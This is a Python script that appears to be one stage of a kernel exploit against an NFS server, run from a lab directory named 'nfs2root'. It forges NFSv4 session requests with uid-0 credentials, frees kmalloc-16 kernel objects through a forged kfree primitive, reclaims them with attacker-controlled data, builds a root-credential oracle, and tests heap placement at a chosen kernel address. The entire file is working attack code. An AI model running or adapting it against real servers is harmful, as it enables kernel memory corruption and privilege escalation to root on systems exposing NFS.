#!/usr/bin/env python3
"""uid-0 oracle (kmalloc-16 fake) + 8-chunk placement, fixed seqid sweep."""
import os,sys,struct,time
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
UB=int(os.environ.get("UB","202006")); WIN=int(os.environ.get("WIN","0xffff8af654f977c8"),0)
_orig=Z.make_ident
def mk(index, tag=None, nslots=Z.SLOTS_PER_PAGE, ngids=Z.NGIDS):
    return Z.Ident(tag if tag is not None else "v%02d"%index,
                   Z.GID_BASE0+Z.GID_STRIDE*index, nslots=nslots, ngids=ngids, uid_base=UB)
Z.make_ident=mk
def un(a):
    try: return struct.unpack_from("<iI",K.read(a,8),0)
    except Exception: return None
def giish(a):
    v=un(a); return v is not None and 1<=v[0]<=30 and v[1]==0
def store_uid(ch,sid,idx,tag,uid,ct,label):
    for q in T.seq_cands(ch,sid,idx):
        try: st=ch.cn.sequence(sid,q,ct,idx,tag=tag,cred=Z.cred_unix(uid,0,()),label=label)[0]
        except Exception: return None
        if st==Z.E_OK: ch.seqid[(sid,idx)]=(q+1)&0xFFFFFFFF; return st
        if st not in (Z.E_MISORDERED,Z.E_FALSE_RETRY,Z.E_REPLAY_CACHE,Z.E_REP_TOO_BIG_TO_CACHE): break
    return st
ch=T._new_chain(); ch.fill96(why="run5")
sid=T.build_victim(ch,None,index=94)
offmap,blob,info=T.wire_map(ch,sid); ch.map_offsets(sid,offmap)
pairs=list(ch.pairs.get(sid,[]))
print("map=%d anchor=%#x pairs=%d win=%#x win_giish=%s"%(len(offmap),info["anchor_off"],len(pairs),WIN,giish(WIN)),flush=True)
# uid 0 in slot 0
s0=0
st=store_uid(ch,sid,s0,b"",0,0,"u0prime")
sl=K.sess(sid); a0s=K.q(sl+176+8*s0); r0=Z.parse_slot_bytes(K.read(a0s,chain_size:=C2.SLOT_SIZE))
A0=r0["gi"]; v0=un(A0)
print("uid0 slot=%d st=%s A0=%#x usage/ng=%s align16=%s"%(s0,Z.status_name(st),A0,v0,A0%16==0),flush=True)
T.rec("r5_A0",A0=A0,usage=None if v0 is None else v0[0],ng=None if v0 is None else v0[1])
# free A0 by principal (kmalloc-16, one kfree) and reclaim with 16-byte name
w,t=pairs[0]
T.kfree_via_forge(ch,sid,w,t,A0,"freeA0")
ra=K.read(A0,8) if un(A0) is not None else b""
print("after kfree A0 raw=%s"%ra.hex(),flush=True)
M0,M1=0xCAFE0001,0xCAFE0002
nm=struct.pack("<IIII",0x40000000,2,M0,M1)
NM=Z.Transport(HOST,PORT,{},"o8nm",timeout=20)
stx,ost=T.xid(NM,nm,label="nameA0")
raw=K.read(A0,16) if un(A0) is not None else b""
print("reclaim16 exact=%s raw=%s exch=%s"%(raw==nm,raw.hex(),ost),flush=True)
if raw==nm:
    # request uid 0 -> slot cred must point at A0 and cache serves the fake
    st2=store_uid(ch,sid,s0,b"",0,0,"u0again")
    r1=Z.parse_slot_bytes(K.read(a0s,C2.SLOT_SIZE))
    print("after uid0 req: slot gi=%#x A0=%#x match=%s usage_now=%s"%(r1["gi"],A0,r1["gi"]==A0,un(A0)),flush=True)
    pos,stp=T.oracle(ch,sid,w,t,A0,0,0,(),"posA0")
    print("ORACLE G=A0 (=%#x) uid0 -> %s (%s)"%(A0,pos,Z.status_name(stp)),flush=True)
    B=WIN if giish(WIN) else None
    if B:
        neg,stn=T.oracle(ch,sid,w,t,B,0,0,(),"negB")
        print("ORACLE G=%#x (ngroups=%s) uid0 -> %s (%s)"%(B,un(B)[1],neg,Z.status_name(stn)),flush=True)
    else: neg=None; stn=None
    T.rec("r5_oracle",A0=A0,pos=pos,negB=neg,B=B)
# placement: 8 chunks at WIN (one 64-byte window), fixed sweep
if all(giish(WIN+8*i) for i in range(8)):
    fr=[]
    for i in range(7,-1,-1):
        w2,t2=pairs[(i+1)%len(pairs)]
        fr.append((WIN+8*i,T.kfree_via_forge(ch,sid,w2,t2,WIN+8*i,"pl%d"%i)))
    print("freed8",[(hex(a),s) for a,s in fr],flush=True)
    N2=Z.Transport(HOST,PORT,{},"pl",timeout=20)
    names=[struct.pack("<II",0x11110000+i,0xA000+i) for i in range(8)]
    for i,x in enumerate(names): T.xid(N2,x,label="pln%d"%i)
    raw=K.read(WIN,0x40); got=[raw[8*i:8*i+8] for i in range(8)]
    ok=[got[i]==names[i] for i in range(8)]
    print("placement8 %s exact=%d/8 got=%s"%("".join("1" if x else "0" for x in ok),sum(ok),[g.hex() for g in got]),flush=True)
    T.rec("r5_order",exact=sum(ok),got=[g.hex() for g in got])
else:
    print("win not giish; skip placement",flush=True)
